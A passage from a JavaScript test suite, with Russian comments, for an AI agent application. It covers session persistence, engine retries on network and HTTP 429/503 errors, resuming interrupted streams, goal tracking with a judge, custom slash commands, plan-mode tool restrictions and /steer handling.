        unlink: (...a) => fsp.unlink(...a),
        writeFile: async (...a) => { await gate; return fsp.writeFile(...a); },
      },
    });
    const pending = slowWriter.save(slowFile, JSON.stringify({ id: 's2', text: 'последний ответ' }));
    slowWriter.flushSync();
    assert.deepEqual(JSON.parse(fs.readFileSync(slowFile, 'utf8')), { id: 's2', text: 'последний ответ' });
    assert.equal(slowWriter.dirtyCount, 0);
    release();
    await pending;

    // Если rename недоступен — fallback пишет файл напрямую и не теряет данные
    const fallbackFile = path.join(dir, 'fallback', 's3.json');
    const fb = new SessionFileWriter({
      fspImpl: {
        mkdir: (...a) => fsp.mkdir(...a),
        unlink: (...a) => fsp.unlink(...a),
        writeFile: (...a) => fsp.writeFile(...a),
        rename: async () => { throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); },
      },
    });
    await fb.save(fallbackFile, JSON.stringify({ id: 's3', ok: true }));
    assert.deepEqual(JSON.parse(fs.readFileSync(fallbackFile, 'utf8')), { id: 's3', ok: true });

    // Сервер и Electron: очередь записи, автосохранение на границах шагов, штатный shutdown через stdin
    const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
    const el = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
    assert.ok(srv.includes('new SessionFileWriter()') && srv.includes('flushAllSessionState') && srv.includes('flushSessionsSync'));
    assert.ok(srv.includes('async function deleteSessionFile') && srv.includes('await deleteSessionFile(id)'));
    assert.ok(srv.includes("ev.type === 'model_start'") && srv.includes('await saveSession(session)'));
    assert.ok(srv.includes('installShutdownChannel()') && srv.includes('gracefulShutdown(exitCode = 0)'));
    assert.ok(el.includes("stdio: ['pipe'") && el.includes("proc.stdin.write('shutdown\\n'") && el.includes('quitFlushStarted') && el.includes('before-quit'));
    const linElPath = fs.existsSync(path.join(ROOT, 'Linux', 'electron', 'main.js'))
      ? path.join(ROOT, 'Linux', 'electron', 'main.js')
      : path.join(ROOT, 'electron', 'main.js');
    const linEl = fs.readFileSync(linElPath, 'utf8');
    assert.ok(linEl.includes("proc.stdin.write('shutdown\\n'"));
    // Живые сессии читаются/сохраняются из памяти (не затираются устаревшим файлом), /steer виден в истории
    const appSrc = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
    const agentSrc = fs.readFileSync(path.join(ROOT, 'src', 'agent.js'), 'utf8');
    assert.ok(srv.includes('activeSessions.get(id) || await loadSession(id)'), 'GET сессии отдаёт live-состояние');
    assert.ok(srv.includes('const live = activeSessions.get(sid) || null;') && srv.includes('s.workspace = ws;\n        // Сохраняем именно live-объект'));
    assert.ok(appSrc.includes("case 'steer':") && appSrc.includes("addUserMessage(String(ev.text || ''), [], true"));
    assert.ok(agentSrc.includes("session.messages.push({ role: 'user', content: st, ts: Date.now(), mid: newMid(), steer: true });"));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('engine: повторы при сетевом сбое и HTTP 429/503, обрыв после токенов → interrupted, отмена без повтора', async () => {
  const http = require('http');
  const retry = { maxRetries: 3, baseDelayMs: 2, maxDelayMs: 5 };
  const sseFull = (text) => [
    'data: ' + JSON.stringify({ choices: [{ delta: { content: text }, finish_reason: null }] }),
    '',
    'data: ' + JSON.stringify({ choices: [{ delta: {}, finish_reason: 'stop' }] }),
    '',
    'data: [DONE]', '', '',
  ].join('\n');
  const sseChunk = (text) => 'data: ' + JSON.stringify({ choices: [{ delta: { content: text }, finish_reason: null }] }) + '\n\n';
  let handler = null;
  let requests = 0;
  const srv = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => { requests++; handler(req, res); });
  });
  await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
  const port = srv.address().port;
  try {
    const engine = new Engine({ baseUrl: `http://127.0.0.1:${port}`, model: 'retry-model', retry });

    // 1) соединение сброшено до заголовков → повтор, в onDelta текст приходит один раз
    requests = 0;
    const deltas = [];
    const notes = [];
    handler = (req, res) => {
      if (requests === 1) { req.socket.destroy(); return; }
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.end(sseFull('После повтора'));
    };
    const r1 = await engine.chat({
      messages: [{ role: 'user', content: '1' }],
      onDelta: (d) => deltas.push(d.text),
      onRetry: (i) => notes.push(i),
    });
    assert.equal(r1.content, 'После повтора');
    assert.equal(r1.interrupted, false);
    assert.equal(requests, 2);
    assert.deepEqual(deltas, ['После повтора']);
    assert.equal(notes.length, 1);
    assert.equal(notes[0].attempt, 2);
    assert.equal(notes[0].maxAttempts, 4);
    assert.equal(notes[0].status, null);
    assert.match(notes[0].reason, /сеть/);

    // 2) HTTP 503 → HTTP 429 → успех; статусы и попытки видны в onRetry
    requests = 0;
    const notes2 = [];
    handler = (req, res) => {
      if (requests === 1) {
        res.writeHead(503, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: { message: 'busy' } }));
        return;
      }
      if (requests === 2) {
        res.writeHead(429, { 'Content-Type': 'application/json', 'Retry-After': '0' });
        res.end('slow down');
        return;
      }
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.end(sseFull('ok'));
    };
    const r2 = await engine.chat({ messages: [{ role: 'user', content: '2' }], onRetry: (i) => notes2.push(i) });
    assert.equal(r2.content, 'ok');
    assert.equal(requests, 3);
    assert.deepEqual(notes2.map((n) => n.status), [503, 429]);
    assert.equal(notes2[1].attempt, 3);

    // 3) поток оборвался после первого токена: повторного запроса нет, частичный текст возвращается как interrupted
    requests = 0;
    let killStream = null;
    const partialDeltas = [];
    handler = (req, res) => {
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.write(sseChunk('Начало '));
      killStream = () => { try { req.socket.destroy(); } catch { /* уже закрыт */ } };
    };
    const r3 = await engine.chat({
      messages: [{ role: 'user', content: '3' }],
      onDelta: (d) => {
        partialDeltas.push(d.text);
        if (killStream) { const k = killStream; killStream = null; setTimeout(k, 10); }
      },
    });
    assert.equal(requests, 1, 'после показанных токенов полный повтор не делается');
    assert.equal(r3.content, 'Начало ');
    assert.equal(r3.interrupted, true);
    assert.equal(r3.incomplete, true);
    assert.match(r3.interrupt_reason, /сеть/);
    assert.equal(r3.tool_calls.length, 0);
    assert.deepEqual(partialDeltas, ['Начало ']);

    // 4) 200 SSE, но соединение оборвалось до первого токена → безопасный повтор
    requests = 0;
    handler = (req, res) => {
      if (requests === 1) {
        res.writeHead(200, { 'Content-Type': 'text/event-stream' });
        res.flushHeaders();
        setTimeout(() => { try { req.socket.destroy(); } catch { /* */ } }, 10);
        return;
      }
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      res.end(sseFull('Целиком'));
    };
    const r4 = await engine.chat({ messages: [{ role: 'user', content: '4' }] });
    assert.equal(r4.content, 'Целиком');
    assert.equal(requests, 2);

    // 5) HTTP 400 не повторяется; статус сохраняется для повтора без картинок в агенте
    requests = 0;
    handler = (req, res) => {
      res.writeHead(400, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: { message: 'image input is not supported' } }));
    };
    await assert.rejects(() => engine.chat({ messages: [{ role: 'user', content: '5' }] }),
      (e) => e.status === 400 && /HTTP 400/.test(e.message) && !/попыт/.test(e.message));
    assert.equal(requests, 1);

    // 6) отмена пользователем во время паузы перед повтором — без лишних запросов
    requests = 0;
    const ac = new AbortController();
    const t0 = Date.now();
    handler = (req, res) => {
      res.writeHead(503, { 'Content-Type': 'application/json' });
      res.end('down');
    };
    await assert.rejects(() => engine.chat({
      messages: [{ role: 'user', content: '6' }], signal: ac.signal,
      retry: { maxRetries: 3, baseDelayMs: 5000, maxDelayMs: 5000 },
      onRetry: () => ac.abort(),
    }), (e) => e.name === 'AbortError');
    assert.equal(requests, 1);
    assert.ok(Date.now() - t0 < 1500);

    // 7) исчерпаны все попытки сетевого сбоя → понятная ошибка с числом попыток и retryable для агента
    const dead = new Engine({
      baseUrl: 'http://127.0.0.1:1', model: 'm',
      retry: { maxRetries: 1, baseDelayMs: 1, maxDelayMs: 2 },
    });
    await assert.rejects(() => dead.chat({ messages: [{ role: 'user', content: '7' }] }),
      (e) => e.retryable === true && e.attempts === 2 && /Не удалось связаться с движком/.test(e.message) && /попыток: 2/.test(e.message));
  } finally {
    srv.close();
  }
});

test('agent: обрыв потока (interrupted) продолжается с места обрыва, попытки видны в note', async () => {
  const dir = tmp('agent-retry-cont');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const calls = [];
  const engine = {
    model: 'mock-retry', contextLength: 100000,
    async chat(opts) {
      calls.push(opts);
      if (typeof opts.onRetry === 'function') opts.onRetry({ attempt: 2, maxAttempts: 6, delayMs: 1000, status: null, reason: 'сеть: ECONNRESET' });
      if (calls.length === 1) {
        opts.onDelta({ type: 'content', text: 'Первая часть ' });
        return {
          content: 'Первая часть ', reasoning: '', tool_calls: [], finish_reason: null,
          timing: {}, incomplete: true, interrupted: true, interrupt_reason: 'сеть: ECONNRESET',
        };
      }
      opts.onDelta({ type: 'content', text: 'вторая часть.' });
      return { content: 'вторая часть.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const session = { id: 'sess-retry', messages: [], workspace: dir };
  const out = await agent.run({ session, userMessage: 'расскажи', workspace: dir, onEvent: (e) => events.push(e) });
  assert.equal(out, 'Первая часть вторая часть.');
  assert.equal(calls.length, 2, 'после обрыва потока агент делает продолжение');
  // Второй вызов содержит частичный ответ ассистента и служебную подсказку продолжить
  const secondMsgs = calls[1].messages;
  assert.ok(secondMsgs.some((m) => m.role === 'assistant' && m.content === 'Первая часть '));
  assert.ok(secondMsgs.some((m) => m.role === 'user' && /оборвался|продолжи/i.test(String(m.content))));
  assert.ok(events.some((e) => e.type === 'note' && /Повторная попытка 2\/6/.test(e.text)), 'попытка повтора показывается в note');
  assert.ok(events.some((e) => e.type === 'note' && /Поток ответа прервался/.test(e.text)), 'обрыв потока показывается в note');
  const contents = events.filter((e) => e.type === 'content').map((e) => e.text).join('');
  assert.equal(contents, 'Первая часть вторая часть.', 'текст не дублируется');
  assert.equal(session.messages[session.messages.length - 1].content, 'Первая часть вторая часть.');
});

test('agent: сетевой сбой и 503 с картинкой не запускают немедленный повтор без изображения', async () => {
  const dir = tmp('agent-retry-noimg');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  const userMsg = [
    { type: 'text', text: 'Что на скриншоте?' },
    { type: 'image_url', image_url: { url: 'data:image/png;base64,iVBORw0KGgo=' } },
  ];
  async function runWithError(makeError) {
    let calls = 0;
    let firstMessages = null;
    const engine = {
      model: 'mock-fail', contextLength: 100000,
      async chat(opts) {
        calls++;
        if (calls === 1) firstMessages = JSON.parse(JSON.stringify(opts.messages));
        throw makeError();
      },
    };
    const agent = new Agent({ engine, registry, memory: null });
    const session = { id: 'sess-fail-' + calls + '-' + Math.random().toString(36).slice(2, 6), messages: [], workspace: dir };
    await assert.rejects(() => agent.run({ session, userMessage: userMsg, displayMessage: 'Скриншот', onEvent: () => {} }), /Движок:/);
    return { calls, firstMessages };
  }
  // сетевой сбой после всех повторов движка: картинки не вырезаем и не делаем ещё один запрос
  const net = new Error('Не удалось связаться с движком: сеть: ECONNRESET (попыток: 6)');
  net.retryable = true; net.attempts = 6;
  const r1 = await runWithError(() => net);
  assert.equal(r1.calls, 1);
  assert.ok(Array.isArray(r1.firstMessages.find((m) => m.role === 'user').content), 'картинка осталась в сообщении');
  // 503 (уже повторялся движком) — тоже не повод отбрасывать изображение
  const r2 = await runWithError(() => Object.assign(new Error('Движок вернул HTTP 503: busy (после 6 попыток)'), { status: 503, attempts: 6 }));
  assert.equal(r2.calls, 1);
  assert.ok(Array.isArray(r2.firstMessages.find((m) => m.role === 'user').content));
});

/* ---------------- Слэш-команды: цели (/goal), планы (/plan), пользовательские команды, /steer, /compact, /refine ---------------- */

test('goals: создание, действия, промпты и разбор ответа судьи', () => {
  const {
    createGoal, normalizeGoal, publicGoal, formatGoalStatus, applyGoalAction,
    buildGoalKickPrompt, buildGoalContinuationPrompt, buildGoalSystem, buildGoalTranscript, parseGoalJudge,
  } = goalsLib;
  assert.throws(() => createGoal('   '), /пустой/i);
  const goal = createGoal('Сделать релиз v2', { maxTurns: 2 });
  assert.equal(goal.status, 'active');
  assert.equal(goal.turns, 0);
  assert.equal(goal.maxTurns, 2);
  assert.equal(goal.lastJudge, null);

  // критерии
  let r = applyGoalAction(goal, 'add', { text: 'тесты проходят' });
  assert.equal(r.ok, true);
  assert.deepEqual(goal.criteria, ['тесты проходят']);
  r = applyGoalAction(goal, 'add', { text: 'тесты проходят' });
  assert.equal(r.ok, true); assert.match(r.message, /уже есть/);
  r = applyGoalAction(goal, 'add', { text: 'сборка собрана' });
  assert.deepEqual(goal.criteria, ['тесты проходят', 'сборка собрана']);
  r = applyGoalAction(goal, 'remove', { spec: '1' });
  assert.equal(r.ok, true); assert.deepEqual(goal.criteria, ['сборка собрана']);
  r = applyGoalAction(goal, 'remove', { spec: '5' });
  assert.equal(r.ok, false);
  r = applyGoalAction(goal, 'remove', { spec: 'all' });
  assert.equal(r.ok, true); assert.deepEqual(goal.criteria, []);
  applyGoalAction(goal, 'add', { text: 'сборка собрана' });

  // статус
  let st = formatGoalStatus(goal);
  assert.match(st, /🎯 Цель: Сделать релиз v2/);
  assert.match(st, /активна · ходов: 0 \/ 2/);
  assert.match(st, /1\. сборка собрана/);
  assert.equal(applyGoalAction(null, 'status').ok, true);
  assert.match(formatGoalStatus(null), /Цель не задана/);
  assert.equal(applyGoalAction(null, 'pause').ok, false);

  // пауза / возобновление с продлением бюджета
  r = applyGoalAction(goal, 'pause');
  assert.equal(r.ok, true); assert.equal(goal.status, 'paused');
  r = applyGoalAction(goal, 'resume', { extraTurns: 5 });
  assert.equal(r.ok, true); assert.equal(goal.status, 'active'); assert.equal(goal.maxTurns, 7);
  goal.turns = 7; goal.status = 'paused';
  r = applyGoalAction(goal, 'resume'); // бюджет исчерпан — продлевается автоматически
  assert.equal(r.ok, true); assert.ok(goal.maxTurns > 7, 'бюджет продлён: ' + goal.maxTurns);
  assert.ok(goal.maxTurns >= goal.turns + 1);

  // бюджет
  r = applyGoalAction(goal, 'setBudget', { maxTurns: 9 });
  assert.equal(r.ok, true); assert.equal(goal.maxTurns, 9);
  assert.equal(applyGoalAction(goal, 'setBudget', { maxTurns: 0 }).ok, false);
  assert.equal(applyGoalAction(goal, 'setBudget', { maxTurns: 1000 }).ok, false);

  // нормализация и публичная копия
  assert.equal(normalizeGoal(null), null);
  assert.equal(normalizeGoal({ text: '' }), null);
  const norm = normalizeGoal({ text: ' Цель ', status: 'weird', turns: 3, maxTurns: -5, criteria: ['a', 'a', ''], lastJudge: { done: 1, progress: ' p ' } });
  assert.equal(norm.text, 'Цель'); assert.equal(norm.status, 'active'); assert.equal(norm.turns, 3); assert.equal(norm.maxTurns, 20);
  assert.deepEqual(norm.criteria, ['a']);
  assert.equal(norm.lastJudge.done, true); assert.equal(norm.lastJudge.progress, 'p');
  const pub = publicGoal(goal);
  assert.equal(pub.id, goal.id); assert.equal(pub.text, goal.text);

  // clear
  r = applyGoalAction(goal, 'clear');
  assert.equal(r.ok, true); assert.equal(r.goal, null);
  assert.equal(applyGoalAction(null, 'pause').ok, false, 'после clear цели нет');

  // промпты
  const g2 = createGoal('Написать отчёт', { maxTurns: 4, criteria: ['есть выводы'] });
  const kick = buildGoalKickPrompt(g2);
  assert.match(kick, /🎯 Цель: Написать отчёт/);
  assert.match(kick, /1\. есть выводы/);
  assert.match(kick, /до 4 ходов/);
  g2.turns = 2;
  const cont = buildGoalContinuationPrompt(g2, { progress: 'собрал данные', reason: 'нет выводов', nextStep: 'напиши выводы' });
  assert.match(cont, /ход 2 из 4/);
  assert.match(cont, /собрал данные/);
  assert.match(cont, /Следующий шаг: напиши выводы/);
  assert.ok(!cont.includes('Пользователь просит продолжить'));
  assert.match(buildGoalContinuationPrompt(g2, null, { manual: true }), /Пользователь просит продолжить/);
  const sys = buildGoalSystem(g2);
  assert.match(sys, /Долгосрочная цель \(goal mode\)/);
  assert.match(sys, /2 из 4/);

  // журнал для судьи: скрытые сообщения пропускаются, инструменты попадают
  const now = g2.createdAt + 6000;
  const session = {
    messages: [
      { role: 'user', content: 'старое сообщение', ts: g2.createdAt - 60000 },
      { role: 'user', content: 'Начни отчёт', ts: now - 5000 },
      { role: 'user', content: 'скрытая инструкция', hidden: true, ts: now - 4000 },
      { role: 'assistant', content: 'Собрал данные', ts: now - 3000, toolCalls: [{ name: 'read_file', ok: true, resultPreview: 'данные 42' }] },
      { role: 'assistant', content: '', hidden: true, ts: now - 2000 },
    ],
  };
  const transcript = buildGoalTranscript(session, g2);
  assert.match(transcript, /Начни отчёт/);
  assert.match(transcript, /read_file: данные 42/);
  assert.ok(!transcript.includes('скрытая инструкция'), 'скрытые сообщения не попадают в журнал');
  assert.ok(!transcript.includes('старое сообщение'), 'журнал начинается с момента постановки цели');

  // разбор ответа судьи
  assert.deepEqual(parseGoalJudge('```json\n{"done": true, "progress": "готово", "reason": "тесты зелёные", "next_step": ""}\n```'),
    { done: true, progress: 'готово', reason: 'тесты зелёные', nextStep: '' });
  const j2 = parseGoalJudge('{"done": "false", "progress": "50%", "next_step": "доделать"}');
  assert.equal(j2.done, false); assert.equal(j2.nextStep, 'доделать');
  assert.equal(parseGoalJudge('не JSON вовсе'), null);
  assert.equal(parseGoalJudge('{"progress": "нет поля done"}'), null);
});

test('goals: judgeGoal спрашивает движок без инструментов и возвращает разобранную оценку', async () => {
  let seen = null;
  const engine = {
    model: 'mock-judge',
    async chat(opts) { seen = opts; return { content: '{"done": false, "progress": "сделано 2 из 3", "reason": "нет теста", "next_step": "добавить тест"}', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} }; },
  };
  const goal = goalsLib.createGoal('Покрыть тестами', { maxTurns: 3 });
  goal.turns = 1;
  const session = { messages: [{ role: 'user', content: 'Покрыть тестами', ts: Date.now() }, { role: 'assistant', content: 'Начал', ts: Date.now(), toolCalls: [{ name: 'write_file', ok: true, resultPreview: 'ok' }] }] };
  const j = await goalsLib.judgeGoal({ engine, session, goal });
  assert.ok(seen && seen.tools === null, 'судья вызывается без инструментов');
  assert.match(seen.messages[0].content, /судья цели/i);
  assert.match(seen.messages[1].content, /Покрыть тестами/);
  assert.match(seen.messages[1].content, /Журнал работы/);
  assert.equal(j.done, false); assert.equal(j.nextStep, 'добавить тест');
});

test('customcommands: frontmatter, $ARGUMENTS/$1..$N, fallback, shell-блоки и приоритет источников', async () => {
  const { parseCommandMarkdown, expandArgsText, expandTemplate, loadCustomCommands, publicCommand, splitArgs } = customCmds;
  const parsed = parseCommandMarkdown(`---\ndescription: "Проверить код"\nagent: plan\nsubagent: true\nargument-hint: "[file]"\n---\n\nПроверь $ARGUMENTS тщательно.\n`, 'review');
  assert.equal(parsed.name, 'review');
  assert.equal(parsed.description, 'Проверить код');
  assert.equal(parsed.agent, 'plan');
  assert.equal(parsed.subagent, true);
  assert.equal(parsed.argsHint, '[file]');
  assert.equal(parsed.template, 'Проверь $ARGUMENTS тщательно.');
  assert.equal(parseCommandMarkdown('Просто шаблон', 'x').template, 'Просто шаблон');

  assert.deepEqual(splitArgs('src/auth.ts "error handling" \'two words\''), ['src/auth.ts', 'error handling', 'two words']);
  assert.equal(expandArgsText('Review $ARGUMENTS for bugs', 'src/auth.ts'), 'Review src/auth.ts for bugs');
  assert.equal(expandArgsText('Check $1. Focus on $2.', 'src/auth.ts "error handling"'), 'Check src/auth.ts. Focus on error handling.');
  assert.equal(expandArgsText('Compare $1 with $2.', 'api stable branch'), 'Compare api with stable branch.');
  assert.equal(expandArgsText('Explain this code clearly.', 'src/cache.ts'), 'Explain this code clearly.\n\nsrc/cache.ts');
  assert.equal(expandArgsText('Explain this code clearly.', ''), 'Explain this code clearly.', 'без аргументов fallback не добавляет пустоту');
  assert.equal(expandArgsText('Pos $1 and $3', 'a b c d'), 'Pos a and c d');
  assert.equal(expandArgsText('Price $0 and $ARGUMENTS!', 'x'), 'Price $0 and x!');

  // shell-блоки: аргументы подставляются до запуска, вывод вставляется
  const cmds = [];
  const out1 = await expandTemplate('Статистика:\n!`git diff --stat $1`', 'HEAD~1', { runShell: async (c) => { cmds.push(c); return `[вывод ${c}]`; } });
  assert.deepEqual(cmds, ['git diff --stat HEAD~1']);
  assert.equal(out1, 'Статистика:\n[вывод git diff --stat HEAD~1]');
  const out2 = await expandTemplate('A !`bad cmd` B', '', { runShell: async () => { throw new Error('boom'); } });
  assert.equal(out2, 'A [ошибка команды: boom] B');
  assert.equal(await expandTemplate('X !`echo 1` Y', '', {}), 'X !`echo 1` Y', 'без runShell блок остаётся как есть');
  const out3 = await expandTemplate('1:!`a` 2:!`b`', '', { runShell: async (c) => `<${c}>` });
  assert.equal(out3, '1:<a> 2:<b>');

  // обнаружение файлов: профиль < .opencode/commands < .opencode/command < .ferst/commands
  const dir = tmp('cmds');
  const dataDir = path.join(dir, 'data');
  const ws = path.join(dir, 'work');
  fs.mkdirSync(path.join(dataDir, 'commands'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.opencode', 'commands', 'team'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.opencode', 'command'), { recursive: true });
  fs.mkdirSync(path.join(ws, '.ferst', 'commands'), { recursive: true });
  fs.writeFileSync(path.join(dataDir, 'commands', 'hello.md'), 'Глобальное приветствие $ARGUMENTS');
  fs.writeFileSync(path.join(ws, '.opencode', 'commands', 'review.md'), '---\ndescription: Ревью\n---\nПроверь $1');
  fs.writeFileSync(path.join(ws, '.opencode', 'commands', 'team', 'check.md'), 'Командная проверка');
  fs.writeFileSync(path.join(ws, '.opencode', 'command', 'legacy.md'), 'Старая папка');
  fs.writeFileSync(path.join(ws, '.ferst', 'commands', 'hello.md'), '---\ndescription: Своё приветствие\n---\nПривет из INFINITY-AGENT $ARGUMENTS');
  fs.writeFileSync(path.join(ws, '.opencode', 'commands', '.hidden.md'), 'скрытый');
  fs.writeFileSync(path.join(ws, '.opencode', 'commands', 'плохое имя.md'), 'кириллица в имени не команда');
  const list = loadCustomCommands({ dataDir, workspace: ws });
  assert.deepEqual(list.map((c) => c.name), ['hello', 'legacy', 'review', 'team/check']);
  const hello = list.find((c) => c.name === 'hello');
  assert.match(hello.template, /Привет из INFINITY-AGENT/, 'команда проекта перекрывает глобальную');
  assert.equal(hello.scope, 'project');
  assert.equal(hello.description, 'Своё приветствие');
  const legacy = list.find((c) => c.name === 'legacy');
  assert.match(legacy.template, /Старая папка/);
  const pub = publicCommand(list.find((c) => c.name === 'review'));
  assert.equal(pub.template, undefined);
  assert.equal(pub.description, 'Ревью');
  assert.equal(pub.file, 'review.md');
  // без workspace находятся только глобальные команды профиля
  const onlyGlobal = loadCustomCommands({ dataDir });
  assert.deepEqual(onlyGlobal.map((c) => c.name), ['hello']);
});

test('plans: PLAN_MODE_TOOLS/промпт, сохранение плана и инструмент plan_save', async () => {
  assert.ok(plansLib.PLAN_MODE_TOOLS.includes('plan_save'));
  assert.ok(plansLib.PLAN_MODE_TOOLS.includes('read_file'));
  assert.ok(plansLib.PLAN_MODE_TOOLS.includes('todo'));
  for (const forbidden of ['write_file', 'edit_file', 'multi_edit', 'run_command', 'run_background', 'create_tool', 'delegate_task', 'cron_add', 'git_commit']) {
    assert.ok(!plansLib.PLAN_MODE_TOOLS.includes(forbidden), `в режиме планирования не должно быть ${forbidden}`);
  }
  assert.match(plansLib.PLAN_MODE_PROMPT, /Режим планирования/);
  assert.match(plansLib.PLAN_MODE_PROMPT, /plan_save/);
  assert.match(plansLib.buildPlanPrompt('Добавить тёмную тему'), /Добавить тёмную тему/);
  assert.match(plansLib.buildPlanPrompt('Добавить тёмную тему'), /plan_save/);
  assert.match(plansLib.buildPlanRunPrompt({ title: 'Т', file: 'data/plans/p.md', content: 'Шаг 1: сделать' }, 'быстро'), /data\/plans\/p\.md[\s\S]*Шаг 1: сделать[\s\S]*быстро/);

  const dir = tmp('plans');
  const plansDir = path.join(dir, 'data', 'plans');
  const rec = await plansLib.savePlan(plansDir, { title: 'Миграция API', content: '## Цель\nПеревести API на v2', steps: ['Обновить роуты', 'Тесты'] });
  assert.ok(rec.id.startsWith('plan-'));
  assert.ok(/^plan-.*миграция-api\.md$/.test(rec.file), rec.file);
  assert.ok(fs.existsSync(rec.absFile));
  const text = fs.readFileSync(rec.absFile, 'utf8');
  assert.match(text, /^# Миграция API/);
  assert.match(text, /## Цель/);
  assert.match(text, /INFINITY-AGENT/);
  assert.deepEqual(rec.steps, ['Обновить роуты', 'Тесты']);
  await assert.rejects(() => plansLib.savePlan(plansDir, { title: 'x', content: 'мало' }), /слишком короткий/i);

  // инструмент plan_save через реестр
  const reg = new ToolRegistry({ root: dir, memory: null, getSettings: () => ({ permissions: { mode: 'auto', rules: [] }, workspace: dir }), permissions: new PermissionManager({ getSettings: () => ({ permissions: { mode: 'auto', rules: [] } }) }) });
  reg.plansDir = plansDir;
  await reg.init();
  assert.ok(reg.list().some((t) => t.name === 'plan_save'), 'инструмент plan_save зарегистрирован');
  const session = { id: 's-plan', messages: [], workspace: dir };
  const out = await reg.execute('plan_save', JSON.stringify({ title: 'План релиза', content: '## Шаги\n1. Собрать\n2. Проверить\n3. Выпустить', steps: ['Собрать', 'Проверить'] }), { session });
  assert.equal(out.ok, true, out.error || '');
  assert.match(out.result, /data\/plans\/.*\.md/);
  assert.ok(session.plan && session.plan.title === 'План релиза', 'план привязан к сессии');
  assert.match(session.plan.file, /data\/plans\/plan-.*\.md/);
  assert.ok(fs.existsSync(path.join(dir, session.plan.file)), 'файл плана создан в data/plans профиля');
  assert.deepEqual(session.plan.steps, ['Собрать', 'Проверить']);
  const bad = await reg.execute('plan_save', JSON.stringify({ title: 'x', content: 'коротко' }), { session });
  assert.equal(bad.ok, false);
});

test('agent: allowedTools (режим планирования), takeSteer (/steer) и forceCompress (/compact)', async () => {
  const dir = tmp('agent-plan-steer');
  const settings = { permissions: { mode: 'auto', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  registry.plansDir = path.join(dir, 'data', 'plans');
  await registry.init();

  // --- allowedTools: схемы фильтруются, запрещённый вызов не выполняется ---
  const seenTools = [];
  let planCalls = 0;
  const planEngine = {
    model: 'mock-plan', contextLength: 100000,
    async chat(opts) {
      planCalls++;
      seenTools.push((opts.tools || []).map((t) => t.function.name));
      if (planCalls === 1) {
        return {
          content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
          tool_calls: [{ id: 'tc_bad', type: 'function', function: { name: 'write_file', arguments: JSON.stringify({ path: 'hack.txt', content: 'нельзя' }) } }],
        };
      }
      if (planCalls === 2) {
        return {
          content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
          tool_calls: [{ id: 'tc_ok', type: 'function', function: { name: 'plan_save', arguments: JSON.stringify({ title: 'План', content: '## Шаги\n1. Сделать раз\n2. Проверить дважды' }) } }],
        };
      }
      return { content: 'План готов.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const planAgent = new Agent({ engine: planEngine, registry, memory: null });
  const planSession = { id: 'sess-plan-mode', messages: [], workspace: dir };
  const planEvents = [];
  const planOut = await planAgent.run({
    session: planSession, userMessage: 'Составь план', onEvent: (e) => planEvents.push(e),
    allowedTools: plansLib.PLAN_MODE_TOOLS,
  });
  assert.match(String(planOut), /План готов/);
  assert.ok(seenTools[0].includes('plan_save') && seenTools[0].includes('read_file'), 'разрешённые инструменты предложены');
  assert.ok(!seenTools[0].includes('write_file') && !seenTools[0].includes('run_command') && !seenTools[0].includes('delegate_task'), 'запрещённые инструменты не предложены');
  const badRes = planEvents.find((e) => e.type === 'tool_result' && e.name === 'write_file');
  assert.ok(badRes && badRes.ok === false && /недоступен/i.test(badRes.error || ''), 'запрещённый вызов отклонён');
  assert.ok(!fs.existsSync(path.join(dir, 'hack.txt')), 'файл не создан запрещённым инструментом');
  const planOk = planEvents.find((e) => e.type === 'tool_result' && e.name === 'plan_save');
  assert.ok(planOk && planOk.ok === true, 'plan_save выполнен');
  assert.ok(planSession.plan && planSession.plan.title === 'План');
  assert.ok(fs.existsSync(path.join(dir, planSession.plan.file)));

  // --- takeSteer: сообщение пользователя подмешивается после шага инструментов ---
  const steerRequests = [];
  let steerCall = 0;
  let steerTaken = 0;
  const steerEngine = {
    model: 'mock-steer', contextLength: 100000,
    async chat(opts) {
      steerCall++;
      steerRequests.push(JSON.parse(JSON.stringify(opts.messages)));
      if (steerCall === 1) {
        return {
          content: '', reasoning: '', finish_reason: 'tool_calls', timing: {},
          tool_calls: [{ id: 'tc_calc', type: 'function', function: { name: 'calc', arguments: JSON.stringify({ expression: '2+2' }) } }],
        };
      }
      return { content: 'Учёл направление.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  const steerAgent = new Agent({ engine: steerEngine, registry, memory: null });
  const steerSession = { id: 'sess-steer', messages: [], workspace: dir };
  const steerEvents = [];
  const steerOut = await steerAgent.run({
    session: steerSession, userMessage: 'Посчитай', onEvent: (e) => steerEvents.push(e),
    takeSteer: async () => { steerTaken++; return steerTaken === 1 ? ['сфокусируйся на тестах'] : []; },
  });
  assert.match(String(steerOut), /Учёл направление/);
  const steerEv = steerEvents.find((e) => e.type === 'steer');
